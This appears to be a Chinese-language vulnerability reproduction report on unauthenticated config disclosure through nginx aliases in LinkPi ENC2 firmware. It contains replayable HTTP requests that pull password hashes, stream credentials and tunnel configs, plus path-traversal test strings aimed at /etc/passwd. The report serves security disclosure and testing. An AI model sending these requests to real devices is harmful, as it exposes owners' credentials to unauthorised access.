# VULN-nginx-config-alias-disclosure —— LinkPi ENC2 20260930 nginx `/config/` alias 未认证敏感配置泄露（口令 md5 哈希、全设备配置、隧道配置）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC2（HiSilicon HI3531DV100，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:7a46fd63a3ae2a8774f7387ef156aa8310e6b8ccec33344009f08ef67eb855be`）
- 发现来源：本轮自审（nginx 面：`/usr/nginx/conf/web.conf` 全部 location/alias/rewrite 的
  授权与路径规范化复核）
- 漏洞组件：`/usr/nginx/conf/web.conf`
  - `location /config/ { alias /link/config/; }` —— 无鉴权地把**整个** `/link/config`
    目录映射到 Web 端口 80；
  - `location /files/`、`/usb/`、`/res/`、`/timezone/` —— 同样无鉴权，且 `autoindex on`
    （JSON 列表）；
  - `location / { root /link/webflex; }` 未禁止访问点文件（`/.htaccess` 可读）。
- 根因：nginx 静态 alias 没有做鉴权或文件白名单。前端页面本身受 `link/session.php` 保护，
  但页面 JS 会用 `queryData("config/...")` 直接 GET 若干 `config/*.json`，于是该 alias 被
  整体开放；`/link/config/passwd.json`（口令哈希）、`/link/config/config.json`（RTSP/SRT/RTMP
  凭据与全部通道配置）、`/link/config/misc/receiver.json`、`/link/config/rproxy/frpc.ini`、
  `/link/webflex/.htaccess` 等**都不该给未认证客户端**，却被直接 200 返回。
- 触发：未认证 `GET /config/passwd.json` 等（见 §4 表）。
- 可观察现象（对照 → 触发）：
  - 对照 1：`GET /dashboard.php` → **302** `/login.php`（PHP 页面有会话门）
  - 对照 2：`GET /config/` → **403**（目录列表被关）
  - 触发：`GET /config/passwd.json` → **200**
    `[{"name":"admin","passwd":"21232f297a57a5a743894a0e4a801fc3"},
    {"name":"superadmin","passwd":"8136684ebace0b40094d37aecf66269f"}]`
    （`md5("admin") == 21232f...`，可离线爆破/撞库）
  - 触发：`GET /config/config.json` → **200**，52618 字节，含
    `"passwd": "admin"`（RTSP 凭据）、`"srt"`、`"udp"`、推流目标等全部配置
  - 触发：`GET /config/service.json` → 200（`telnet:true, ssh:true, onvif:true, ndi:true ...`）
  - 触发：`GET /config/misc/receiver.json` → 200（RTMP `uname`/`passwd`、SRT 参数）
  - 触发：`GET /config/rproxy/frpc.ini` → 200（FRP 隧道配置）
  - 触发：`GET /.htaccess` → 200（内部认证改写规则，暴露 `verify=true&login=true` 机制）
  - 触发：`GET /files/`、`/usb/`、`/res/`、`/timezone/` → 200 JSON 目录列表（无鉴权）
  - 来源：容器侧 PHP 观察到的客户端地址非回环（见 §6 说明）
- 证据（本目录）：
  - `evidence/VULN-nginx-config-alias-disclosure.pcap` —— 本次真实抓包（sha256/帧数见 `evidence/SHA256SUMS` 与 `MANIFEST.json`）
  - `poc/VULN-nginx-config-alias-disclosure.py` —— 可独立运行的 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告
- 估计严重度：CWE-200 / CWE-552（关键配置与凭据材料未授权暴露），CVSS 3.1
  `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N` = **7.5**
  （未认证读取口令哈希 + 全部设备/隧道/推流配置；不含写入或执行）

## 2. 前置条件与边界

- 需要的配置：**无**。199 固件出厂 `web.conf` 即包含上述 location；nginx 与 php 默认启动。
- 触发条件：能访问 Web 端口 80（真机默认 `192.168.88.88` 或用户配置地址）。
- 不需要：不需要会话、不需要 Digest、不需要任何凭据。
- 严重度说明（如实）：在**出厂默认**配置下暴露的凭据多为默认值（RTSP/SRT/RTMP 默认
  admin/admin，FRP 为占位 `ServerIP`），真正外泄的秘密是 `passwd.json` 里 `admin`/`superadmin`
  的 md5 口令哈希（可离线爆破，`superadmin` 口令在常见字典下未命中）以及设备完整配置。
  一旦部署方改动过推流/接收/隧道口令，同一接口直接泄露第三方凭据与流地址，因此按
  C:H 计。此前其它条目的报告（`REPORT-VULN-relay-saveconfigfile-filewrite-rce.md` §7、
  `REPORT-VULN-uploadpatch-tar-symlink-rce.md` §7）也记录了「`/config/passwd.json` 可未认证直读」，
  但作为附带信息未单列；本条目把它作为独立根因（nginx 配置缺陷）单列，判为 7.5。
- 已测非漏洞（反例，均为负结果）：
  - 目录穿越被 nginx 规范化：`/config/../webflex/login.php`、`/config/%2e%2e/webflex/login.php`、
    `/config/..%2fwebflex/login.php`、`/config/%2e%2e%2fwebflex%2flogin.php`、`/config/../etc/passwd`、
    `/config//etc/passwd` 全部 404（`--path-as-is`）；`/res/../config/passwd.json` 200 是因为
    规范化后就是 `/config/passwd.json`，不是逃逸。
  - `/config/passwd.json/` → 404；`/config/passwd.json%00.txt` → 400。
  - POST/PUT/DELETE/OPTIONS `/config/passwd.json` → 405（无 dav，无写入）。
  - `/alarm/` → 404（`/link/web/alarm` 在镜像内不存在）。
- 明确不覆盖：真机挂载 U 盘后 `/files/`、`/usb/` 目录下录像文件的可读性（实验室容器
  `/root/usb` 为空，列表为 `[]`）；`/snap/`、`/hls/`（`/tmp` 下，目录列表 403、需已知文件名）。

## 3. 复现环境

- **固件**：`rootfs-enc2-20260930.zip`，sha256 `cf6a085a4e20d24c71d0e7503679e89387117c6ca2ec0040d9f825809aae9f59`；
  解包 rootfs 的 `/usr/nginx/conf/web.conf`、`/link/config/*`、`/link/webflex/.htaccess` 为原样文件。
- **镜像**：`linkpi-enc2:20260930`（完整镜像名带配置的 image_prefix，MANIFEST 中为脱敏 tag），
  digest `sha256:7a46fd63a3ae2a8774f7387ef156aa8310e6b8ccec33344009f08ef67eb855be`；
  `docker run -itdP --name linkpi_enc2_20260930_webphp <image>`（仅发布 80/tcp）；
  `nginx/1.22.1`。
- 相关 nginx 配置（固件原始，未修改）：
  - `web.conf`：
    `location /config/ { alias /link/config/; ... }`、
    `location /files/ { alias /root/usb/; autoindex on; autoindex_format json; }`、
    `location /usb/ { alias /root/usb/; autoindex on; autoindex_format json; }`、
    `location /res/ { alias /link/res/; autoindex on; autoindex_format json; }`、
    `location /timezone/ { alias /link/config/misc/timezone/; autoindex on; autoindex_format json; }`、
    `include /link/webflex/.htaccess;`
  - 前端 JS `assets/js/vue.hooks.js`：`queryData("config/config.json")` 等，说明
    `/config/` alias 是前端数据通道；前端是「按文件名取」，nginx 却是「整目录开」。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc2_20260930_webphp <image>
PORT=$(docker port linkpi_enc2_20260930_webphp 80/tcp | sed 's/.*://')
bash $KIT/scripts/repro-verify.sh poc/VULN-nginx-config-alias-disclosure.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-nginx-config-alias-disclosure \
    --capture-port "$PORT" --iface lo0 --update-manifest
# 末行 REPRO_VERIFY: PASS
```

PoC 发出的请求（均带 `X-Repro-Nonce`）：

| # | 方法/路径 | 实测 |
|---|---|---|
| 1 | `GET /dashboard.php` | 302 `/login.php`（对照） |
| 2 | `GET /config/` | 403（对照：目录列表关闭） |
| 3 | `GET /config/passwd.json` | 200，admin/superadmin 的 md5 哈希；`md5("admin")` 命中 admin 哈希 |
| 4 | `GET /config/config.json` | 200，52618 字节，含 `"passwd"` 与 `"rtsp"` |
| 5 | `GET /config/service.json` | 200，`telnet`/`ssh` 等开关 |
| 6 | `GET /config/misc/receiver.json` | 200，RTMP `uname`/`passwd` |
| 7 | `GET /config/rproxy/frpc.ini` | 200，FRP 隧道配置 |
| 8 | `GET /.htaccess` | 200，内部 rewrite 规则 |
| 9 | `GET /files/` `/usb/` `/res/` `/timezone/` | 200 JSON autoindex |
| 10 | `GET /link/Local/get_net_state` | 200 `禁止访问：仅限本地调用`（来源 attestation，见 §6） |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：`GET /dashboard.php` → 302（UI 有会话门）

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-fbd19fa76119eb4e09854390
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=3551a8d4c19b9c18f5a9f79c9ac66afd; path=/
Location: /login.php
```

### 第 2 步：对照：`GET /config/` 目录列举 → 403（autoindex 关闭）

```http
GET /config/ HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-fbd19fa76119eb4e09854390
Connection: close
```

**关键响应**：

```http
HTTP/1.1 403 Forbidden
Content-Type: text/html

<html>
<head><title>403 Forbidden</title></head>
<body>
<center><h1>403 Forbidden</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 3 步：触发：`GET /config/passwd.json` → 200，admin / superadmin 的 md5

```http
GET /config/passwd.json HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-fbd19fa76119eb4e09854390
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

[{"name":"admin","passwd":"21232f297a57a5a743894a0e4a801fc3"},{"name":"superadmin","passwd":"8136684ebace0b40094d37aecf66269f"}]
```

### 第 4 步：触发：`GET /config/config.json` → 200，完整编码/流配置

```http
GET /config/config.json HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-fbd19fa76119eb4e09854390
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

[
  {
    "id": 0,
    "name": "HDMI-A",
    "type": "vi",
    "enable": true,
    "enable2": false,
    "encv": {
      "width": 1920,
      "height": 1080,
      "framerate": 30,
      "bitrate": 4000,
      "rcmode": "cbr",
      "lowLatency": false,
      "gop": 2,
      "codec": "h264",
      "profile": "high",
  …
```

### 第 5 步：触发：`GET /config/service.json` → 200，各服务开关

```http
GET /config/service.json HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-fbd19fa76119eb4e09854390
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "telnet":true,
    "ssh":true,
    "php":true,
    "nginx":true,
    "crond":true,
    "onvif":true,
    "ndi":true,
    "sls":true,
    "frp":false,
    "trans":false
}
```

### 第 6 步：触发：`GET /config/rproxy/frpc.ini` → 200，frp 隧道配置

```http
GET /config/rproxy/frpc.ini HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-fbd19fa76119eb4e09854390
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/octet-stream

[common]
server_addr = ServerIP
server_port = 7000

[http]
type = tcp
local_port = 80 
remote_port = 7080

[ssh]
type = tcp
local_port = 22
remote_port = 7022

[rtmp]
type = tcp
local_port = 1935 
remote_port = 1935

[rtsp]
type = tcp
local_port = 554 
remote_port = 554

[srt]
type = udp
local_port = 9001
remote_port =…
```

### 第 7 步：触发：静态资源清单 `GET /files/` / `GET /res/` / `GET /timezone/` → 200（只读目录列举）

```http
GET /timezone/ HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-fbd19fa76119eb4e09854390
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

[
{ "name":"zoneinfo", "type":"directory", "mtime":"Wed, 05 Aug 2026 08:02:06 GMT" },
{ "name":"tzselect.json", "type":"file", "mtime":"Wed, 05 Aug 2026 08:02:06 GMT", "size":41 }
]
```

### 第 8 步：对照：`GET /link/Local/get_net_state` → 200 `禁止访问：仅限本地调用`（远端来源被拒）

```http
GET /link/Local/get_net_state HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-fbd19fa76119eb4e09854390
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=e0f7cbf4d77d6f4e51b93f4eb526b6eb; path=/

{
    "data": "",
    "status": "error",
    "msg": "禁止访问：仅限本地调用"
}
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-nginx-config-alias-disclosure.pcap`：**166 帧**；sha256 `84948a0be1b7305d5aae9e3cc6715d9956839f7f48baa66d93075f28996a0066`
- nonce：`RV-fbd19fa76119eb4e09854390`（`MANIFEST.json` 同名；PCAP 原始字节含该 `X-Repro-Nonce` 头 **13** 处，等于本次 PoC 给出的带 nonce 请求数，证明抓包来自本次运行）
- 抓包：iface `lo0`，filter `tcp port 57227`（宿主发布端口）
- 逐帧（`tshark` 复核；13 个 HTTP 请求、13 条 TCP 会话、共 166 帧）：
  - 帧 5 `GET /dashboard.php` → 帧 7（`302`）
  - 帧 17 `GET /config/` → 帧 19（`403`）
  - 帧 29 `GET /config/passwd.json` → 帧 31（`200`）
  - 帧 41 `GET /config/config.json` → 帧 52（`200`）
  - 帧 63 `GET /config/service.json` → 帧 65（`200`）
  - 帧 75 `GET /config/misc/receiver.json` → 帧 77（`200`）
  - 帧 87 `GET /config/rproxy/frpc.ini` → 帧 89（`200`）
  - 帧 99 `GET /.htaccess` → 帧 101（`200`）
  - 帧 111 `GET /files/` → 帧 113（`200`）
  - 帧 123 `GET /usb/` → 帧 125（`200`）
  - 帧 135 `GET /res/` → 帧 137（`200`）
  - 帧 147 `GET /timezone/` → 帧 149（`200`）
  - 帧 159 `GET /link/Local/get_net_state` → 帧 161（`200`）

### 5.2 关键响应（摘录）

- `GET /config/passwd.json` 200：
  `[{"name":"admin","passwd":"21232f297a57a5a743894a0e4a801fc3"},{"name":"superadmin","passwd":"8136684ebace0b40094d37aecf66269f"}]`
- `GET /config/config.json` 200 首段：`[ { "id": 0, "name": "HDMI", "type": "vi", ... "stream": {... "rtsp": {"name":"admin","passwd":"admin"...}} ]`
- `GET /.htaccess` 200：
  `location /link {rewrite ^(.*)/link/([a-zA-Z0-9\_]+)/([a-zA-Z0-9\_]+)$ $1/link/monitor.php?class=$2&func=$3&verify=true&login=true last;}`

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 对照 1 | `GET /dashboard.php` | 302 `/login.php` | 302 |
| 对照 2 | `GET /config/` | 403 | 403 |
| 触发 1 | `GET /config/passwd.json` | 200 含 admin/superadmin md5 | 200（哈希与 `md5("admin")` 一致） |
| 触发 2 | `GET /config/config.json` | 200 全配置 | 200（52618 字节） |
| 触发 3 | `GET /config/service.json` 等 | 200 | 200 |
| 触发 4 | `GET /.htaccess` | 200 | 200 |
| 触发 5 | `GET /files/` 等 autoindex | 200 | 200 |
| 来源 | `GET /link/Local/get_net_state` | 非本地 → 拒绝 | `禁止访问：仅限本地调用` |

说明：静态 alias 不执行代码，无法像 webshell 那样在响应里回显 `REMOTE_ADDR`；第 10 步用
`Link\Api\Local::get_net_state`（只依据 `$_SERVER['REMOTE_ADDR'] === '127.0.0.1'` 判断）
作为来源 attestation：返回「禁止访问：仅限本地调用」说明 php-fpm 看到的客户端地址不是
回环地址（本实验室为 Docker Desktop 转发地址 192.168.65.1）。该请求仅用于证明来源，不是本条的漏洞端点。

## 7. 没测 / 未成功的部分（如实边界）

- 真机 U 盘录像的可读性（`/files/`、`/usb/` 列表）在实验室为空目录，未实测文件下载；
  日志显示 `/files/`、`/usb/` 均为 200 JSON 数组。
- `/snap/`、`/hls/`（alias `/tmp/...`）目录列表 403，未枚举具体文件名；其内容为运行期
  生成的录像/截图临时文件，未纳入本条。
- 未发现 alias 路径穿越、方法绕过或扩展名绕过（见 §2 的负结果）。
- 未测真机语言包/主题等 UI 依赖是否会影响收紧 alias 的可行性（不在复现范围）。
- 本条为 nginx 配置面的配置泄露；与已交付的 PHP 面 RCE 条目（`relay.php`、`monitor.php`、
  `uploadRes/uploadPatch/uploadConf` 等）不同根因，且已在该处被当作读回通道使用。

## 8. 参考

- 固件 `/usr/nginx/conf/web.conf`、`/link/config/passwd.json`、`/link/config/config.json`、
  `/link/config/misc/receiver.json`、`/link/config/rproxy/frpc.ini`、`/link/webflex/.htaccess`（20260930 原样）
- 已交付：`REPORT-VULN-relay-saveconfigfile-filewrite-rce.md` §7、`REPORT-VULN-uploadpatch-tar-symlink-rce.md` §7
